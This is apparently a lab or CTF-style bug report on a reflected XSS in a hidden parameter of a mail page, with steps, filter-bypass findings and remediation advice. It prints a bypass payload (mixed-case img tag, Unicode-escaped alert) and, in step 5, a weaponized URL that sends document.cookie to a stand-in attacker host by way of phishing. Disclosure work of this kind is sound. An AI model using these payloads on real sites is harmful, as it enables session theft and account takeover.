## Title
Unauthenticated Reflected XSS in Mail Page Hidden Parameter Bypasses Tag and Function Filter via Unicode Escaping Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the mail page at `https://mail.pwnedbox.site/`. The visible input fields are encoded, but a hidden parameter reflects user input into the HTTP response without context-aware output encoding. The filter blocks the `<script>` tag, requires escaping of the surrounding `<title>` context, and blocks the literal `alert` function. These can all be bypassed using a mixed-case `image` tag, a context breakout, and Unicode escaping `(\u0061lert(1))`, executing arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://mail.pwnedbox.site/`

## Payload Used
```
  '"<><iMg src=x onerror=\u0061lert(1)>
```
## POC / Steps to Reproduce
1. Interacting with the text boxes at `https://mail.pwnedbox.site/` leads us to disovering both input is encoded as can be seen from the source code.
    <img width="960" height="540" alt="SCR-20261129-lwzw" src="https://github.com/user-attachments/assets/47a537b8-d346-47dc-a476-733232984426" />
    <img width="960" height="540" alt="SCR-20261129-lxai" src="https://github.com/user-attachments/assets/d140841b-ac71-4531-b474-aec649837b51" />

2. Searching for other hidden parameters, we find the `cat`, `id`, `number`, `page` and `page.id` parameters.
    <img width="1037" height="126" alt="Screenshot 2026-11-29 at 9 05 05 PM" src="https://github.com/user-attachments/assets/0f2ceb3d-ab3b-4608-a375-217ff03f8bce" />

3. Insert the payload into the parameter to see if it is reflected.
  - Here it is found that the `<script>` tag with its uppercase and lowercase combinations is being filtered.
  - Also, the `<title>` tag needs to be escaped.
  - Subsequently the function `alert` also needs to be escaped.
  <img width="960" height="540" alt="SCR-20261129-lxlo" src="https://github.com/user-attachments/assets/4862fb7a-51fe-44cd-bdfe-62cb081556f4" />
  <img width="960" height="540" alt="SCR-20261129-lxye" src="https://github.com/user-attachments/assets/1bd266d4-e64f-4dff-bf4c-2a7510fd4ddb" />

4. Trying other payloads like `'"<><iMg src=x onerror=\u0061lert(1)>` shows payload execution and is reflected in the source code.
    <img width="960" height="540" alt="SCR-20261129-lxye" src="https://github.com/user-attachments/assets/39960e27-d3dd-4506-8ef1-477e463bdbd0" />
    <img width="960" height="540" alt="SCR-20261129-sgcy" src="https://github.com/user-attachments/assets/4304b17d-5716-4aff-83d1-d1235ef951f3" />

5. Craft a weaponized URL (e.g., `https://mail.pwnedbox.site/?number=<iMg src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat the title parameter as untrusted even though it is hidden from the UI.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Values placed inside a <title> element must be HTML-entity encoded so that `</title>` cannot break out of the context.
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
